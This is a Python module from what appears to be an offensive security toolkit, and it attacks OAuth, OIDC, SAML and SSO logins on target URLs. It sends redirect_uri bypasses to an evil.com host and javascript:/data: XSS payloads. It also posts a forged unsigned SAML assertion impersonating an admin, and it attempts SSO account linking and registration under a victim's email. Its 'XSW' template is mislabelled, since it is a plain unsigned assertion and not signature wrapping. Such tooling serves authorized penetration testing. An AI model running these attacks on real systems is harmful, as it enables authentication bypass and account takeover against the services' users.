#!/usr/bin/env python3
"""
oauth_sso.py - OAuth 2.0 / OIDC / SAML / SSO Attack Module

Covers:
- PKCE downgrade (exchange code without code_verifier)
- OAuth state parameter fixation / CSRF
- Access token leakage via Referer header
- OAuth token replay across clients / audiences
- SAML XML signature wrapping (XSW) attacks
- SSO account linking bypass via email match
- Open redirect in redirect_uri
- Implicit flow token theft
- Authorization code interception
- OAuth scope escalation
"""

import requests
import re
import sys
import time
import base64
import hashlib
import os
import json
import urllib.parse
from urllib.parse import urljoin, urlparse, parse_qs, urlencode, urlunparse
from typing import List, Optional, Dict

try:
    from modules._differential import probe_reachable, unreachable_report
except ImportError:  # direct execution from modules/
    from _differential import probe_reachable, unreachable_report

requests.packages.urllib3.disable_warnings()

FINDINGS = []


def finding(severity, title, url, detail="", evidence=""):
    f = {"module": "oauth_sso", "severity": severity, "title": title,
         "url": url, "detail": detail, "evidence": evidence[:500]}
    FINDINGS.append(f)
    color = {"CRITICAL": "\033[1;31m", "HIGH": "\033[0;31m",
             "MEDIUM": "\033[0;33m", "LOW": "\033[0;34m"}.get(severity, "")
    print(f"{color}[{severity}]\033[0m {title}")
    print(f"   {url}")
    if evidence:
        print(f"   {evidence[:150]}")


# ─────────────────────────────────────────────────────────
# OAuth Discovery
# ─────────────────────────────────────────────────────────

DISCOVERY_PATHS = [
    "/.well-known/openid-configuration",
    "/.well-known/oauth-authorization-server",
    "/oauth/.well-known/openid-configuration",
    "/auth/.well-known/openid-configuration",
    "/api/oauth/.well-known/openid-configuration",
    "/oauth2/.well-known/openid-configuration",
    "/.well-known/jwks.json",
    "/oauth/authorize",
    "/oauth2/authorize",
    "/auth/oauth/authorize",
    "/connect/authorize",
    "/api/auth/oauth",
    "/sso/saml",
    "/saml/sso",
    "/saml2/sso",
]


def discover_oauth_endpoints(base_url: str, session: requests.Session) -> Dict:
    """Discover OAuth/OIDC endpoints from well-known URLs."""
    print(f"\033[1;35m[*] OAuth discovery: {base_url}\033[0m")
    endpoints = {}
    for path in DISCOVERY_PATHS:
        url = urljoin(base_url, path)
        try:
            r = session.get(url, verify=False, timeout=8, allow_redirects=False)
            if r.status_code == 200:
                ct = r.headers.get("Content-Type", "")
                if "json" in ct:
                    try:
                        data = r.json()
                        if any(k in data for k in ["authorization_endpoint", "token_endpoint",
                                                     "issuer", "jwks_uri"]):
                            print(f"   [+] OIDC config: {url}")
                            endpoints.update(data)
                            # Check for PKCE support
                            pkce_methods = data.get("code_challenge_methods_supported", [])
                            if "S256" not in pkce_methods and "plain" not in pkce_methods:
                                finding("MEDIUM", "OIDC config: PKCE not advertised (downgrade possible)",
                                        url, "code_challenge_methods_supported missing/empty",
                                        str(pkce_methods))
                    except Exception:
                        pass
                elif r.status_code not in [301, 302, 404]:
                    # Could be HTML OAuth login page
                    if "oauth" in url.lower() or "authorize" in url.lower():
                        endpoints.setdefault("authorize_page", url)
        except Exception:
            pass
    return endpoints


# ─────────────────────────────────────────────────────────
# PKCE Downgrade
# ─────────────────────────────────────────────────────────

def test_pkce_downgrade(authorize_url: str, session: requests.Session,
                         client_id: str = "test_client",
                         redirect_uri: str = "https://localhost/callback"):
    """
    Test if the authorization server accepts code exchange without code_verifier.
    Flow: initiate auth with PKCE → exchange code without verifier.
    """
    print(f"\033[1;35m[*] PKCE downgrade test: {authorize_url}\033[0m")

    # Generate a real PKCE pair
    verifier = base64.urlsafe_b64encode(os.urandom(32)).rstrip(b"=").decode()
    challenge = base64.urlsafe_b64encode(
        hashlib.sha256(verifier.encode()).digest()
    ).rstrip(b"=").decode()

    state = base64.urlsafe_b64encode(os.urandom(16)).decode().rstrip("=")

    # Build authorization URL with PKCE
    params = {
        "response_type": "code",
        "client_id": client_id,
        "redirect_uri": redirect_uri,
        "scope": "openid profile email",
        "state": state,
        "code_challenge": challenge,
        "code_challenge_method": "S256",
    }
    auth_url = f"{authorize_url}?{urlencode(params)}"

    try:
        r = session.get(auth_url, verify=False, timeout=10, allow_redirects=False)
        # In a real test we'd extract the code from the redirect
        # For detection, check if server rejects the request
        if r.status_code in [200, 302]:
            finding("MEDIUM", "OAuth authorize endpoint responds — PKCE downgrade needs manual verification",
                    auth_url,
                    "Exchange the authorization code without code_verifier to test downgrade",
                    f"Status: {r.status_code}")
    except Exception:
        pass

    # Test: send authorize request WITHOUT PKCE — if server allows it, downgrade possible
    params_no_pkce = {
        "response_type": "code",
        "client_id": client_id,
        "redirect_uri": redirect_uri,
        "scope": "openid profile email",
        "state": state,
    }
    auth_url_no_pkce = f"{authorize_url}?{urlencode(params_no_pkce)}"
    try:
        r2 = session.get(auth_url_no_pkce, verify=False, timeout=10, allow_redirects=False)
        if r2.status_code in [200, 302]:
            # Server didn't reject non-PKCE request
            finding("HIGH",
                    "OAuth server accepts authorization requests without PKCE",
                    auth_url_no_pkce,
                    "Server did not require code_challenge — PKCE is optional/bypassable",
                    f"Status without PKCE: {r2.status_code}")
    except Exception:
        pass


# ─────────────────────────────────────────────────────────
# State Parameter / CSRF
# ─────────────────────────────────────────────────────────

def test_oauth_state_fixation(authorize_url: str, callback_url: str,
                               session: requests.Session,
                               client_id: str = "test_client"):
    """Test OAuth state fixation and CSRF (missing/predictable state)."""
    print(f"\033[1;35m[*] OAuth state test: {authorize_url}\033[0m")

    # Test 1: Missing state parameter
    params_no_state = {
        "response_type": "code",
        "client_id": client_id,
        "redirect_uri": callback_url,
        "scope": "openid profile",
    }
    try:
        r = session.get(f"{authorize_url}?{urlencode(params_no_state)}",
                        verify=False, timeout=10, allow_redirects=False)
        if r.status_code in [200, 302]:
            # Check if redirect contains code without state validation
            loc = r.headers.get("Location", "")
            if "code=" in loc and "state=" not in loc:
                finding("HIGH",
                        "OAuth: state parameter not enforced (CSRF possible)",
                        authorize_url,
                        "Authorization code returned without state validation",
                        f"Location: {loc[:200]}")
            elif r.status_code == 200:
                finding("MEDIUM",
                        "OAuth: server accepts requests without state parameter",
                        authorize_url,
                        "Server did not reject missing state — verify CSRF protection",
                        f"Status: 200")
    except Exception:
        pass

    # Test 2: Predictable state values
    for predictable_state in ["1", "123", "abc", "state", "csrf", "0"]:
        params_pred = {
            "response_type": "code",
            "client_id": client_id,
            "redirect_uri": callback_url,
            "scope": "openid",
            "state": predictable_state,
        }
        try:
            r2 = session.get(f"{authorize_url}?{urlencode(params_pred)}",
                             verify=False, timeout=5, allow_redirects=False)
            if r2.status_code in [200, 302]:
                finding("LOW",
                        f"OAuth: server accepts predictable state value '{predictable_state}'",
                        authorize_url,
                        "State validation may be client-side only",
                        f"Status: {r2.status_code}")
                break
        except Exception:
            pass


# ─────────────────────────────────────────────────────────
# Token Leakage via Referer
# ─────────────────────────────────────────────────────────

def test_token_referer_leakage(base_url: str, session: requests.Session):
    """
    Detect access_token / id_token in URLs (query params → Referer leakage).
    Look for implicit flow usage (response_type=token).
    """
    print(f"\033[1;35m[*] Token Referer leakage scan: {base_url}\033[0m")

    # Crawl for pages that might have token in URL
    paths = ["/callback", "/oauth/callback", "/auth/callback",
             "/signin-oidc", "/api/auth/callback", "/#access_token=test"]

    for path in paths:
        url = urljoin(base_url, path)
        try:
            r = session.get(url + "?access_token=test_leak_detection_token"
                            "&token_type=bearer",
                            verify=False, timeout=8)
            # Check if token appears in a subsequent request's Referer
            # (simulation — real test requires browser interaction)
            if r.status_code not in [404]:
                finding("MEDIUM",
                        "Potential implicit flow callback endpoint (tokens in URL → Referer leak)",
                        url,
                        "access_token in URL query string is logged in server access logs and sent in Referer",
                        f"Status: {r.status_code}")
        except Exception:
            pass

    # Look for implicit flow in OAuth config
    try:
        r = session.get(urljoin(base_url, "/.well-known/openid-configuration"),
                        verify=False, timeout=8)
        if r.status_code == 200:
            data = r.json()
            rt = data.get("response_types_supported", [])
            if "token" in rt or "id_token token" in rt:
                finding("HIGH",
                        "OAuth: implicit flow supported (access_token in URL → Referer/log leakage)",
                        urljoin(base_url, "/.well-known/openid-configuration"),
                        "response_types_supported includes implicit flow",
                        str(rt))
    except Exception:
        pass


# ─────────────────────────────────────────────────────────
# OAuth Token Replay / Audience Confusion
# ─────────────────────────────────────────────────────────

def test_token_replay(base_url: str, session: requests.Session,
                       auth_token: str = None):
    """Test if a token issued for one resource server works on another (aud confusion)."""
    if not auth_token:
        return

    print(f"\033[1;35m[*] Token replay / audience test: {base_url}\033[0m")

    # Try the same token on different API paths
    paths_to_try = [
        "/api/admin/users", "/api/internal/", "/api/v2/",
        "/admin/api/", "/internal/api/", "/partner/api/",
    ]

    for path in paths_to_try:
        url = urljoin(base_url, path)
        for auth_header in [
            {"Authorization": f"Bearer {auth_token}"},
            {"Authorization": f"Bearer {auth_token}", "X-Client-ID": "other_service"},
        ]:
            try:
                r = session.get(url, headers={**dict(session.headers), **auth_header},
                                verify=False, timeout=8)
                if r.status_code == 200:
                    # Got 200 on a path we shouldn't have access to
                    finding("HIGH",
                            "OAuth token accepted on unexpected resource path (audience confusion?)",
                            url, f"Token accepted on {path} without scope restriction",
                            r.text[:200])
            except Exception:
                pass


# ─────────────────────────────────────────────────────────
# OAuth redirect_uri Manipulation
# ─────────────────────────────────────────────────────────

REDIRECT_URI_BYPASSES = [
    "https://evil.com",
    "https://evil.com/",
    "https://evil.com/callback",
    "{base}@evil.com",
    "{base}.evil.com",
    "{base}%40evil.com",
    "{base}%2F%2Fevil.com",
    "{base}/../../../evil.com",
    "javascript:alert(1)",
    "data:text/html,<script>alert(1)</script>",
    "//evil.com",
]


def test_redirect_uri_bypass(authorize_url: str, session: requests.Session,
                              legitimate_redirect: str,
                              client_id: str = "test_client"):
    """Test redirect_uri validation for open redirect / token theft."""
    print(f"\033[1;35m[*] redirect_uri bypass: {authorize_url}\033[0m")
    parsed = urlparse(legitimate_redirect)
    base = f"{parsed.scheme}://{parsed.netloc}"

    for bypass_template in REDIRECT_URI_BYPASSES:
        bypass = bypass_template.replace("{base}", base)
        params = {
            "response_type": "code",
            "client_id": client_id,
            "redirect_uri": bypass,
            "scope": "openid",
            "state": "teststate",
        }
        try:
            r = session.get(f"{authorize_url}?{urlencode(params)}",
                            verify=False, timeout=8, allow_redirects=False)
            loc = r.headers.get("Location", "")
            if ("evil.com" in loc or "javascript:" in loc or "data:" in loc):
                finding("CRITICAL",
                        f"OAuth redirect_uri bypass accepted: {bypass}",
                        authorize_url,
                        f"Server redirected to attacker-controlled URI",
                        f"Location: {loc[:200]}")
            elif r.status_code in [200, 302] and "error" not in loc:
                finding("HIGH",
                        f"OAuth redirect_uri not strictly validated: {bypass[:60]}",
                        authorize_url,
                        "Server accepted redirect_uri without 'error' response",
                        f"Status: {r.status_code}, Location: {loc[:100]}")
        except Exception:
            pass


# ─────────────────────────────────────────────────────────
# OAuth Scope Escalation
# ─────────────────────────────────────────────────────────

def test_scope_escalation(authorize_url: str, session: requests.Session,
                           client_id: str = "test_client",
                           redirect_uri: str = "https://localhost/callback"):
    """Test if server grants more scopes than requested."""
    escalation_scopes = [
        "openid profile email phone address",
        "openid admin",
        "openid profile read:admin write:admin",
        "openid profile offline_access",
        "openid profile api:full",
        "admin:all offline_access",
    ]

    for scope in escalation_scopes[:3]:
        params = {
            "response_type": "code",
            "client_id": client_id,
            "redirect_uri": redirect_uri,
            "scope": scope,
            "state": base64.urlsafe_b64encode(os.urandom(8)).decode(),
        }
        try:
            r = session.get(f"{authorize_url}?{urlencode(params)}",
                            verify=False, timeout=8, allow_redirects=False)
            if r.status_code in [200, 302] and "error" not in r.headers.get("Location", ""):
                finding("MEDIUM",
                        f"OAuth server accepts elevated scope request: {scope[:60]}",
                        authorize_url,
                        "Server did not reject unknown/elevated scopes — verify token contents",
                        f"Status: {r.status_code}")
        except Exception:
            pass


# ─────────────────────────────────────────────────────────
# SAML XML Signature Wrapping (XSW)
# ─────────────────────────────────────────────────────────

SAML_XSW_TEMPLATES = [
    # XSW1: Move signature to new element
    """<samlp:Response xmlns:samlp="urn:oasis:names:tc:SAML:2.0:protocol"
        xmlns:saml="urn:oasis:names:tc:SAML:2.0:assertion">
      <saml:Assertion ID="_evil" Version="2.0">
        <saml:Issuer>https://evil.com</saml:Issuer>
        <saml:Subject>
          <saml:NameID>admin@target.com</saml:NameID>
        </saml:Subject>
        <saml:AttributeStatement>
          <saml:Attribute Name="email">
            <saml:AttributeValue>admin@target.com</saml:AttributeValue>
          </saml:Attribute>
          <saml:Attribute Name="role">
            <saml:AttributeValue>admin</saml:AttributeValue>
          </saml:Attribute>
        </saml:AttributeStatement>
      </saml:Assertion>
    </samlp:Response>""",
]

SAML_ACS_PATHS = [
    "/saml/acs", "/saml2/acs", "/saml/consume",
    "/sso/saml", "/auth/saml/callback",
    "/api/auth/saml", "/saml/SSO",
    "/Saml2/Acs", "/signin-saml",
]


def test_saml_xsw(base_url: str, session: requests.Session):
    """Test SAML ACS endpoints for signature wrapping."""
    print(f"\033[1;35m[*] SAML XSW test: {base_url}\033[0m")

    for path in SAML_ACS_PATHS:
        url = urljoin(base_url, path)
        try:
            # First probe
            probe = session.get(url, verify=False, timeout=5)
            if probe.status_code == 404:
                continue
            print(f"   [+] Found SAML endpoint: {url}")
        except Exception:
            continue

        for template in SAML_XSW_TEMPLATES:
            encoded = base64.b64encode(template.encode()).decode()
            try:
                r = session.post(url,
                                 data={"SAMLResponse": encoded, "RelayState": "/"},
                                 headers={"Content-Type": "application/x-www-form-urlencoded"},
                                 verify=False, timeout=10,
                                 allow_redirects=True)

                # Success indicators
                success_signs = [
                    "dashboard", "logged in", "welcome", "admin",
                    "profile", "home", "account",
                ]
                fail_signs = [
                    "invalid signature", "signature verification",
                    "assertion", "error", "failed", "invalid saml",
                ]

                body_lower = r.text.lower()
                if any(s in body_lower for s in success_signs):
                    finding("CRITICAL",
                            "SAML XSW: Unsigned assertion accepted — authentication bypass",
                            url,
                            "SAMLResponse with forged assertion authenticated as admin",
                            r.text[:300])
                elif not any(s in body_lower for s in fail_signs):
                    if r.status_code in [200, 302]:
                        finding("HIGH",
                                "SAML ACS accepted forged SAMLResponse without clear error",
                                url,
                                "No signature error detected — manual verification required",
                                r.text[:200])
            except Exception:
                pass


# ─────────────────────────────────────────────────────────
# SSO Account Linking Bypass
# ─────────────────────────────────────────────────────────

def test_sso_account_linking(base_url: str, session: requests.Session,
                              target_email: str = "admin@example.com"):
    """
    Test SSO account linking bypass via email match.
    If a victim account exists with email X, and an attacker links
    an SSO identity with email X, they may gain access.
    """
    print(f"\033[1;35m[*] SSO account linking bypass: {base_url}\033[0m")

    link_paths = [
        "/api/auth/link", "/auth/link",
        "/api/account/link-social", "/account/sso/link",
        "/api/sso/link", "/social/link",
        "/api/oauth/link", "/connect/link",
    ]

    for path in link_paths:
        url = urljoin(base_url, path)
        payloads = [
            {"email": target_email, "provider": "google", "token": "fake_oauth_token"},
            {"email": target_email, "provider": "github", "access_token": "fake_token"},
            {"email": target_email, "sso_token": "fake_sso_token"},
        ]
        for payload in payloads[:1]:
            try:
                r = session.post(url, json=payload, verify=False, timeout=8)
                body = r.text.lower()
                if r.status_code in [200, 201]:
                    finding("CRITICAL",
                            f"SSO account linking accepted for {target_email}",
                            url,
                            "Server accepted SSO link request — may allow account takeover",
                            r.text[:300])
                elif "already linked" in body or "exists" in body:
                    finding("MEDIUM",
                            f"SSO account linking endpoint confirmed for {target_email}",
                            url,
                            "Email exists error reveals account — test with real OAuth token",
                            r.text[:200])
            except Exception:
                pass

    # Test: register with existing email via SSO (pre-registration attack)
    register_sso_paths = [
        "/api/auth/register", "/auth/sso/register",
        "/api/oauth/register", "/register/sso",
    ]
    for path in register_sso_paths:
        url = urljoin(base_url, path)
        payload = {
            "email": target_email,
            "provider": "google",
            "oauth_token": "fake_token",
            "name": "Attacker",
        }
        try:
            r = session.post(url, json=payload, verify=False, timeout=8)
            if r.status_code in [200, 201]:
                finding("HIGH",
                        "SSO pre-registration with existing email may succeed",
                        url,
                        f"Server returned {r.status_code} for SSO register with {target_email}",
                        r.text[:300])
        except Exception:
            pass


# ─────────────────────────────────────────────────────────
# OAuth Authorization Code Interception
# ─────────────────────────────────────────────────────────

def test_code_interception(base_url: str, session: requests.Session):
    """Check for authorization code reuse and lack of single-use enforcement."""
    print(f"\033[1;35m[*] Authorization code interception check: {base_url}\033[0m")

    token_paths = ["/oauth/token", "/oauth2/token", "/auth/token",
                   "/api/auth/token", "/token", "/connect/token"]

    for path in token_paths:
        url = urljoin(base_url, path)
        # Try to exchange a fake/reused code
        for _ in range(2):  # Submit same code twice
            payload = {
                "grant_type": "authorization_code",
                "code": "AAAABBBBCCCC1234",  # Fake code
                "redirect_uri": "https://localhost/callback",
                "client_id": "test_client",
            }
            try:
                r = session.post(url, data=payload,
                                 headers={"Content-Type": "application/x-www-form-urlencoded"},
                                 verify=False, timeout=8)
                if r.status_code == 200:
                    try:
                        data = r.json()
                        if "access_token" in data:
                            finding("CRITICAL",
                                    "OAuth: authorization code accepted (possible reuse vulnerability)",
                                    url,
                                    "Token endpoint returned access_token for test code",
                                    str(data)[:300])
                    except Exception:
                        pass
            except Exception:
                pass


# ─────────────────────────────────────────────────────────
# Main runner
# ─────────────────────────────────────────────────────────

def run(targets: List[str], auth_token: str = None,
        target_email: str = "admin@example.com",
        client_id: str = "test_client"):

    session = requests.Session()
    session.headers.update({"User-Agent": "Mozilla/5.0 (Pentest; RedTeam/1.0)"})
    if auth_token:
        session.headers["Authorization"] = f"Bearer {auth_token}"

    for base_url in targets:
        ok, reason = probe_reachable(session, base_url)
        if not ok:
            unreachable_report(__name__, base_url, reason)
            continue

        print(f"\n\033[1;35m[*] OAuth/SSO → {base_url}\033[0m")

        # Discover endpoints
        endpoints = discover_oauth_endpoints(base_url, session)

        auth_ep = endpoints.get("authorization_endpoint",
                                urljoin(base_url, "/oauth/authorize"))
        token_ep = endpoints.get("token_endpoint",
                                 urljoin(base_url, "/oauth/token"))
        callback = urljoin(base_url, "/callback")

        # Run all checks
        test_pkce_downgrade(auth_ep, session, client_id=client_id,
                            redirect_uri=callback)
        test_oauth_state_fixation(auth_ep, callback, session, client_id=client_id)
        test_token_referer_leakage(base_url, session)
        test_token_replay(base_url, session, auth_token=auth_token)
        test_redirect_uri_bypass(auth_ep, session, callback, client_id=client_id)
        test_scope_escalation(auth_ep, session, client_id=client_id,
                               redirect_uri=callback)
        test_saml_xsw(base_url, session)
        test_sso_account_linking(base_url, session, target_email=target_email)
        test_code_interception(base_url, session)

    return FINDINGS


if __name__ == "__main__":
    targets = sys.argv[1:] or ["http://localhost:8080"]
    results = run(targets)
    print(f"\n[+] {len(results)} findings")
